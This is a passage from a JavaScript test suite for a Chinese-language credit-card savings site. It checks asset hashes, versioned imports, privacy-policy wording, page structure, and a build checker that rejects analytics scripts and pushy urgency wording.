    'images/marker-shadow.png': '264f5c640339f042dd729062cfc04c17f8ea0f29882b538e3848ed8f10edb4da',
  };
  assert.deepEqual(ver.sha256, known);
  const files = walk(dir).map((f) => f.slice(dir.length + 1)).filter((f) => f !== 'VERSION.json').sort();
  assert.deepEqual(files, Object.keys(known).sort());
  for (const f of files) assert.equal(createHash('sha256').update(readFileSync(join(dir, f))).digest('hex'), known[f], f);
  // 建置輸出的是同一份內容
  for (const f of files) assert.equal(createHash('sha256').update(readFileSync(join(fx.dir, 'assets/vendor/leaflet', f))).digest('hex'), known[f], f);
  assert.ok(!existsSync(join(fx.dir, 'assets/vendor/leaflet/VERSION.json')));
});

test('動態匯入帶版本：app.js 裡的 nearby.js 與 game-ui.js 用的是同一個資產版本', () => {
  const app = read(fx.dir, 'assets/app.js');
  const ver = (read(fx.dir, 'index.html').match(/assets\/app\.js\?v=([0-9a-f]+)"/) || [])[1];
  assert.match(ver, /^[0-9a-f]{10}$/);
  assert.ok(app.includes(`import('./nearby.js?v=${ver}')`), 'nearby.js');
  assert.ok(app.includes(`import('./game-ui.js?v=${ver}')`), 'game-ui.js');
  assert.ok(!/import\(\s*['"]\.\/[\w.-]+\.js['"]\s*\)/.test(app), '沒有不帶版本的動態匯入');
  for (const f of readdirSync(join(fx.dir, 'assets')).filter((x) => x.endsWith('.js'))) {
    const src = read(fx.dir, `assets/${f}`);
    assert.ok(!/from\s+['"]\.\/[\w.-]+\.js['"]/.test(src) && !/import\(\s*['"]\.\/[\w.-]+\.js['"]\s*\)/.test(src), `${f} 有不帶版本的匯入`);
  }
});

test('關於頁：隱私的例外與限制、位置與地圖各段、圖磚提供者的隱私政策、排行與聲明的新增項目', () => {
  for (const t of [fx, osm, none]) {
    const about = read(t.dir, 'about/index.html');
    const privacy = sectionOf(about, 'privacy');
    // 既有的那一段逐字保留，新段落緊接在後面並以「例外與限制如下。」開頭
    assert.ok(text(privacy).includes('查詢器的消費金額與篩選條件、深色模式設定只存在你自己的瀏覽器（localStorage）'));
    assert.match(privacy, /網站代管商可能保留一般的連線紀錄。<\/p>\s*<p>例外與限制如下。<\/p>\s*<p><strong>經營者與聯絡方式<\/strong>：本站由省錢羅盤站方經營。/);
    assert.match(privacy, /<strong>代管商與連線紀錄<\/strong>：/);
    assert.ok(text(privacy).includes('也沒有啟用代管商的流量分析功能或把紀錄轉送到別處'));
    assert.match(privacy, /<strong>進度與徽章<\/strong>：「我的羅盤」的等級、徽章與任務<strong>要你按「好，開始記錄」之後才會儲存<\/strong>/);
    assert.ok(text(privacy).includes('不記金額，也不記位置'));
    // 當天的清單不是時間到就自己消失：要等使用者隔天以後再開啟本站才清（規格 3.9），文案要照實寫
    assert.ok(text(privacy).includes('只用來避免重複計算；隔天以後再開啟本站時才會清掉，在那之前會留在瀏覽器裡'));
    assert.ok(!text(privacy).includes('隔天清掉'));
    // 會存的東西照實列全（和 game-ui.js 的詢問全文、「看看存了什麼」一致）；沒有店點資料的建置不提附近清單
    for (const w of ['次數與有查詢的天數', '查過哪些通路類別', '開始記錄與取得徽章、完成任務的日期', '有沒有整理過自己的卡', '看過有上限的條件', '當天查過的通路、看過條件的卡與比較過的通路']) assert.ok(text(privacy).includes(w), w);
    assert.equal(text(privacy).includes('用過附近清單'), t !== none);
    if (t === none) assert.ok(!text(privacy).includes('附近清單'));
    // 同意之前就會留下的分頁註記（sessionStorage）也要講：問過了、清除後這次瀏覽不記錄
    assert.ok(text(privacy).includes('只留在這個分頁、關掉分頁就消失的註記（sessionStorage），都不含查詢內容'));
    assert.ok(text(privacy).includes('這一個在你回答之前就會留下'));
    assert.ok(text(privacy).includes('這次瀏覽不記錄、不詢問'));
    assert.ok(text(sectionOf(about, 'disclaimer')).includes('不以未成年人為對象'));
    assert.ok(text(sectionOf(about, 'disclaimer')).includes('沒有價值、不能兌換'));
  }
  for (const t of [fx, osm]) {
    const about = read(t.dir, 'about/index.html');
    const privacy = sectionOf(about, 'privacy');
    assert.match(privacy, /<strong>位置與地圖<\/strong>：「附近」頁只有在你按下「用我的位置找附近」之後，才會向瀏覽器要求位置。/);
    assert.ok(text(privacy).includes('每格約 10 公里見方'));
    assert.ok(text(privacy).includes('使用附近店點功能時，檔名會包含你查的方格編號'));
    assert.match(privacy, /街道底圖（圖磚）由 OpenStreetMap 基金會及其內容傳遞服務商 提供/);
    assert.match(privacy, /<a href="https:\/\/osmfoundation\.org\/wiki\/Privacy_Policy" target="_blank" rel="noopener">對方的隱私政策 ↗<\/a>/);
    assert.ok(text(sectionOf(about, 'rank')).includes('沒有付費露出或贊助圖釘'));
    assert.ok(text(sectionOf(about, 'disclaimer')).includes('「附近」頁地圖的街道底圖來自 OpenStreetMap，是使用者開啟後才載入的外部內容。'));
  }
  const about = read(none.dir, 'about/index.html');
  assert.ok(!about.includes('位置與地圖') && !about.includes('街道底圖') && !about.includes('付費露出') && !about.includes('店點位置') && !about.includes('方格'));
});

test('「我的羅盤」頁：存在、不給搜尋引擎、不在 sitemap、標題不重複；主選單的「我的羅盤」只在有 JavaScript 時顯示', () => {
  for (const t of [fx, none]) {
    const me = read(t.dir, 'me/index.html');
    assert.match(me, /<title>我的羅盤｜省錢羅盤<\/title>/);
    assert.match(me, /<meta name="robots" content="noindex">/);
    assert.match(me, /<h1>我的羅盤<\/h1>\s*<p class="lead">這一頁的內容都只存在這台裝置的這個瀏覽器。/);
    assert.match(me, /<p class="hint no-js-only">這一頁需要 JavaScript 才能顯示。/);
    assert.match(me, /<div id="me-app" class="js-only"><p class="hint">載入中…<\/p><\/div>/);
    assert.ok(text(me).includes('沒有價值、不能兌換、不會抽獎'));
    assert.match(me, /<a class="js-only" id="me-link" href="\.\.\/me\/" aria-current="page">我的羅盤<span id="me-lv"><\/span><\/a>/);
    assert.equal(me.match(/aria-current="page"/g).length, 1);
    assert.ok(!read(t.dir, 'sitemap.xml').includes('/me/'));
    const titles = walk(t.dir).filter((f) => f.endsWith('.html')).map((f) => (readFileSync(f, 'utf8').match(/<title>([^<]*)/) || [])[1]);
    assert.equal(titles.filter((x) => x === '我的羅盤｜省錢羅盤').length, 1);
    assert.equal(new Set(titles).size, titles.length);
  }
});

test('首頁與每一頁：沒有行內指令、行內樣式與事件屬性、沒有重複的 id；主選單的項目齊全、通知容器緊接在頁首後面', () => {
  for (const t of [fx, osm, none]) {
    for (const f of walk(t.dir).filter((x) => x.endsWith('.html'))) {
      const html = readFileSync(f, 'utf8');
      for (const m of html.matchAll(/<script\b([^>]*)>/g)) assert.ok(/\ssrc="/.test(m[1]) || /application\/ld\+json/.test(m[1]), `${f} 有行內指令`);
      const tags = html.replace(/<script[\s\S]*?<\/script>/g, '');
      assert.ok(!/<style[\s>]/.test(tags) && !/<[a-z][^>]*\sstyle\s*=/i.test(tags) && !/<[a-z][^>]*\son[a-z]+\s*=/i.test(tags), f);
      const nav = html.match(/<nav id="site-nav"[^>]*>([\s\S]*?)<\/nav>/)[1];
      const items = nav.match(/<a [^>]*>/g);
      // 主選單依這次建置輸出了什麼推算：原本就有的 10 個去處一定都在，有店家活動多一項、有附近地圖再多一項
      const names = [...nav.matchAll(/<a [^>]*>([\s\S]*?)<\/a>/g)].map((m) => text(m[1]));
      const promos = /<body[^>]* data-promos="1"/.test(html), geo = /<body[^>]* data-geo="1"/.test(html);
      assert.deepEqual(names, [...(promos ? ['店家活動'] : []), ...(geo ? ['附近'] : []), '刷哪張卡', '信用卡', '行動支付', '數位帳戶', '到期清單', '攻略', '理財', '首頁', '我的羅盤', '關於'], f);
      // 只有「我的羅盤」要靠 JavaScript 才有內容（「附近」頁沒有 JavaScript 時有通路清單）
      assert.deepEqual(names.filter((_, i) => /class="js-only"/.test(items[i])), ['我的羅盤'], f);
      if (geo) assert.match(items[names.indexOf('附近')], /href="(?:[^"#]*nearby\/|\.\/)"/, f);
      assert.equal((nav.match(/<a class="js-only" id="me-link" href="[^"]*me\/"/g) || []).length, 1, f);
      assert.match(html, /<\/header>\s*<div class="g-toast js-only" id="g-toast" hidden><\/div>\s*<main id="main"/);
    }
    const home = read(t.dir, 'index.html');
    const ids = [...home.matchAll(/\sid="([^"]+)"/g)].map((m) => m[1]);
    assert.deepEqual(ids.filter((x, i) => ids.indexOf(x) !== i), []);
  }
});

test('check-dist：擋代管商的分析指令檔、「我的羅盤」沒寫不能兌換、遊戲化程式出現催促字眼、格子檔和索引不一致', () => {
  const t = build({ GEO_DIR: FIXTURE });
  assert.equal(run('scripts/check-dist.mjs', [t.name]).status, 0);
  const expectFail = (rel, edit, re) => {
    const file = join(t.dir, rel);
    const orig = readFileSync(file, 'utf8');
    const changed = edit(orig);
    assert.notEqual(changed, orig, rel);
    writeFileSync(file, changed);
    const r = run('scripts/check-dist.mjs', [t.name]);
    writeFileSync(file, orig);
    assert.equal(r.status, 1, r.out);
    assert.match(r.out, re);
  };
  expectFail('index.html', (s) => s.replace('</body>', '<script defer src="/_vercel/insights/script.js"></script></body>'), /index\.html：含追蹤碼/);
  expectFail('about/index.html', (s) => s.replace('</body>', '<script defer src="/_vercel/speed-insights/script.js"></script></body>'), /含追蹤碼/);
  expectFail('index.html', (s) => s.replace('</body>', '<script defer src="https://static.cloudflareinsights.com/beacon.min.js"></script></body>'), /含追蹤碼/);
  expectFail('me/index.html', (s) => s.replace('不能兌換', '不可交換'), /me\/：必須寫明等級與徽章「不能兌換」/);
  expectFail('assets/game-ui.js', (s) => `${s}\n// 把握最後機會\n`, /assets\/game-ui\.js：含催促字眼「把握」「最後機會」/);
  expectFail('assets/game.js', (s) => `${s}\nexport const X = '限時';\n`, /assets\/game\.js：含催促字眼「限時」/);
  expectFail('me/index.html', (s) => s.replace('載入中…', '明天再來'), /me\/：含催促字眼「明天再來」/);
  expectFail('data/geo/index.json', (s) => s.replace('"1214_250":1', '"1214_250":2'), /1214_250\.json 的筆數（1）和索引的 2 不符/);
  expectFail('nearby/index.html', (s) => s.replace('示範用的虛構店點，不是 OpenStreetMap 資料。', '店點資料 © OpenStreetMap 貢獻者，依開放資料庫授權提供。').replace(/示範用的虛構店點/g, '店點'), /必須標示「示範用的虛構店點」/);
  expectFail('about/index.html', (s) => s.replace('例外與限制如下。', ''), /必須有「例外與限制」的段落/);
  // 「附近」頁：入口、錨點、短版與完整的隱私說明、主選單的目前位置，少一樣就擋
  expectFail('index.html', (s) => s.replace('<a class="btn" href="./nearby/">', '<a class="btn" href="./channels/">'), /首頁的「附近」入口（#nearby）沒有連到「附近」頁/);
  expectFail('index.html', (s) => s.replace(/<section class="nearby-entry"[\s\S]*?<\/section>/, ''), /首頁沒有「附近」的入口 #nearby/);
  expectFail('nearby/index.html', (s) => s.replace('#finder">首頁的查詢器', '#no-such-anchor">首頁的查詢器'), /nearby\/index\.html：連結的錨點不存在 \S*#no-such-anchor/);
  expectFail('nearby/index.html', (s) => s.replace(/(<span id="n-privacy-loc">)[^<]*/, '$1座標只在瀏覽器裡用。'), /短版隱私說明（#n-privacy）必須提到「方格」/);
  expectFail('nearby/index.html', (s) => s.replace('會收到你的 IP；還沒選過時，', '會收到你的 IP；'), /短版隱私說明（#n-privacy）必須提到「還沒選過時」/);
  expectFail('nearby/index.html', (s) => s.replace('不會把座標傳到任何伺服器', ''), /「了解詳情」（#n-privacy-more）必須有「不會把座標傳到任何伺服器」/);
  // 完整說明裡的三段揭露：底圖業者收到什麼、座標不寫進儲存空間、代管商的連線紀錄看得出方格
  expectFail('nearby/index.html', (s) => s.replace(/載入時，對方的伺服器會收到你的 IP 位址[^。]*。/, ''), /「了解詳情」（#n-privacy-more）必須有「對方的伺服器會收到你的 IP 位址」/);
  expectFail('nearby/index.html', (s) => s.replace('，也不會寫進瀏覽器的儲存空間', ''), /「了解詳情」（#n-privacy-more）必須有「不會寫進瀏覽器的儲存空間」/);
  expectFail('nearby/index.html', (s) => s.replace(/本站的代管商因此可能從連線紀錄[^。]*。/, ''), /「了解詳情」（#n-privacy-more）必須有「本站的代管商因此可能從連線紀錄」/);
  // 同一頁的錨點壞掉、sitemap 少了「附近」頁
  expectFail('nearby/index.html', (s) => s.replace('href="#n-list-h"', 'href="#n-list-x"'), /nearby\/index\.html：連結的錨點不存在 #n-list-x/);
  expectFail('index.html', (s) => s.replace('href="#main"', 'href="#mian"'), /index\.html：連結的錨點不存在 #mian/);
  expectFail('sitemap.xml', (s) => s.replace(/<url><loc>[^<]*\/nearby\/<\/loc>.*?<\/url>/, ''), /sitemap\.xml 沒有「附近」頁/);
  expectFail('nearby/index.html', (s) => s.replace(' aria-current="page">附近', '>附近'), /主選單沒有標出目前位置/);
  expectFail('nearby/index.html', (s) => s.replace(' id="nearby-nojs"', ''), /少了沒有 JavaScript 時的替代內容/);
  const nearPage = join(t.dir, 'nearby/index.html');
  const nearHtml = readFileSync(nearPage, 'utf8');
  rmSync(nearPage);
  const gone = run('scripts/check-dist.mjs', [t.name]);
  writeFileSync(nearPage, nearHtml);
  assert.equal(gone.status, 1);
  assert.match(gone.out, /連結失效 \S*nearby\//);
  assert.match(gone.out, /有店點資料，但沒有「附近」頁/);
  rmSync(join(t.dir, 'assets/vendor/leaflet/LICENSE'));
  const r = run('scripts/check-dist.mjs', [t.name]);
  assert.equal(r.status, 1);
  assert.match(r.out, /缺少 assets\/vendor\/leaflet\/LICENSE/);
  // 真實資料的寫法：「附近」頁少了 OpenStreetMap 的出處連結要擋
  const o = build({ GEO_DIR: OSM_DIR });
  const file = join(o.dir, 'nearby/index.html');
  const orig = readFileSync(file, 'utf8');
  writeFileSync(file, orig.replace(/<p class="muted small" id="n-attr">[\s\S]*?<\/p>/, '<p class="muted small" id="n-attr"></p>'));
  const r2 = run('scripts/check-dist.mjs', [o.name]);
  assert.equal(r2.status, 1);
  assert.match(r2.out, /必須有連到 https:\/\/www\.openstreetmap\.org\/copyright 的出處連結/);
});

test('空殼模組的匯出簽章（契約）：nearby、nearby-map、game、game-ui', async () => {
  const game = await import('../src/assets/game.js');
  assert.deepEqual(Object.keys(game).sort(), ['ACTIONS', 'BADGES', 'LEVELS', 'ONCE', 'QUESTS', 'ROSE', 'VERSION', 'award', 'defaults', 'describe', 'levelOf', 'sanitize', 'zoneOf']);
  assert.equal(game.VERSION, 1);
  assert.deepEqual(game.ACTIONS, { query: { xp: 2, cap: 5 }, cond: { xp: 2, cap: 5 }, compare: { xp: 2, cap: 3 } });
  assert.deepEqual(game.ONCE, { quest: 10, rose: 5 });
  assert.deepEqual(game.LEVELS.map((l) => l[0]), [0, 30, 80, 150, 250, 380, 540, 740]);
  assert.deepEqual(game.levelOf(0), { level: 1, title: '新手上路', floor: 0, next: 30 });
  assert.deepEqual(game.levelOf(740), { level: 8, title: '掌舵人', floor: 740, next: null });
  const src = (f) => readFileSync(join(root, 'src/assets', f), 'utf8');
  assert.match(src('nearby.js'), /export async function init\(\w+, deps\)/);
  assert.match(src('nearby.js'), /export function destroy\(\)/);
  assert.match(src('nearby-map.js'), /export async function createMap\(el, cfg, hooks\)/);
  assert.match(src('game-ui.js'), /export function init\(deps\)/);
  assert.match(src('game-ui.js'), /export function page\(\)/);
  // app.js 傳給兩個模組的 deps 與動態匯入的寫法
  const app = src('app.js');
  assert.match(app, /const deps = \{ loadData, store, href, BASE, TODAY, SPA, owned, saveOwned, calm, emit, drain \};/);
  assert.ok(app.includes("import('./nearby.js')") && app.includes("import('./game-ui.js')"));
  // 樣式表的兩個區塊：起訖註解各出現一次，而且在列印區塊之前
  const css = src('style.css');
  const marks = ['/* === nearby:start === */', '/* === nearby:end === */', '/* === game:start === */', '/* === game:end === */'].map((m) => { assert.equal(css.split(m).length, 2, m); return css.indexOf(m); });
  assert.ok(marks.every((p, i) => i === 0 || p > marks[i - 1]) && marks[3] < css.indexOf('@media print'));
});
